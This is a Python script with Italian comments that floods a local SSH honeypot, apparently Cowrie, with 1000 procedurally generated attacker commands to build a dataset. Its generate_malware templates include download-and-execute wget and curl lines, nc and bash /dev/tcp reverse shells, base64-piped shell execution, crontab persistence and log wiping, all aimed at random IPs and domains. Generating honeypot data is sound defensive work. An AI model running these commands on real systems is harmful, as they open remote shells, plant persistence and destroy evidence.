import paramiko
import time
import random
import string

# Coordinate Honeypot
HOST = '127.0.0.1'
PORT = 2222
USER = 'root'
PASSWORD = 'password'

# --- FUNZIONI DI GENERAZIONE CASUALE (DATA AUGMENTATION) ---
def rand_ip():
    return f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"

def rand_port():
    return random.randint(1024, 65535)

def rand_domain():
    words = ['update', 'patch', 'bot', 'cnc', 'miner', 'sys', 'win', 'xmr']
    ext = ['.com', '.net', '.ru', '.cn', '.top', '.xyz']
    return f"{random.choice(words)}{random.choice(words)}{random.choice(ext)}"

def rand_file():
    chars = ''.join(random.choices(string.ascii_lowercase + string.digits, k=6))
    return chars

# --- TEMPLATE DI ATTACCO ---
def generate_noise():
    dirs = ['/tmp', '/var/log', '/etc', '/dev/shm', '/root']
    flags = ['-la', '-l', '-a', '-lh', '-R']
    return random.choice([
        f"ls {random.choice(flags)} {random.choice(dirs)}",
        f"cd {random.choice(dirs)} && pwd",
        f"echo '{rand_file()}' > /dev/null",
        "whoami", "id", "uname -r"
    ])

def generate_discovery():
    ports = [22, 80, 443, 3306, 8080]
    return random.choice([
        f"nmap -p {random.choice(ports)} {rand_ip()}",
        f"ping -c {random.randint(1,5)} {rand_ip()}",
        # QUI LA FIX: Limitiamo a /etc e buttiamo l'output nel nulla
        f"find /etc -name '*.{random.choice(['conf', 'pem', 'log', 'txt'])}' > /dev/null 2>&1",
        "cat /etc/passwd | grep sh",
        "netstat -anp | grep ESTABLISHED",
        "route -n", "arp -a"
    ])

def generate_malware():
    domain = rand_domain()
    ip = rand_ip()
    file = rand_file()
    port = rand_port()
    
    return random.choice([
        # Download e Esecuzione (Wget/Curl)
        f"wget http://{domain}/{file}.sh -O /tmp/{file} && chmod 777 /tmp/{file} && /tmp/{file}",
        f"curl -s http://{ip}:{port}/payload.bin > /dev/shm/{file} && ./{file}",
        # Reverse Shell
        f"nc -e /bin/sh {ip} {port}",
        f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
        # Offuscamento Base64
        f"echo 'd2dldCBodHRwOi8v{domain}' | base64 -d | sh",
        # Persistenza (Cronjobs)
        f"echo '* * * * * root /tmp/{file}' >> /etc/crontab",
        # Pulizia tracce
        "rm -rf /var/log/* && history -c"
    ])

# --- LOOP DI ATTACCO MASSIVO ---
NUMERO_ATTACCHI = 1000

print(f"🚀 Inizio iniezione di {NUMERO_ATTACCHI} comandi unici procedurali...")

# Creiamo una funzione per ricollegarci al volo se veniamo cacciati
def connetti_honeypot():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username=USER, password=PASSWORD, timeout=5)
    return c

client = connetti_honeypot()

for i in range(1, NUMERO_ATTACCHI + 1):
    category_choice = random.choices(
        [generate_noise, generate_discovery, generate_malware], 
        weights=[0.3, 0.3, 0.4] 
    )[0]
    
    cmd = category_choice()
    
    if i % 50 == 0:
        print(f"[{i}/{NUMERO_ATTACCHI}] 💥 Iniettato: {cmd}")
        
    try:
        # Invio comando
        stdin, stdout, stderr = client.exec_command(cmd, timeout=2)
        
        # Diciamo a Cowrie: "Ho finito, chiudi questo canale" così non si satura
        stdout.channel.close()
        
    except Exception:
        # Se Cowrie va in panico e ci disconnette (WinError 10038), noi rientriamo!
        try:
            client.close()
        except:
            pass
            
        time.sleep(1) # Un secondo di respiro per il server
        client = connetti_honeypot() # Riconnessione automatica
        
    time.sleep(0.2) 

print("\n🎉 Generazione completata! Il sensore è sopravvissuto.")
try:
    client.close()
except:
    pass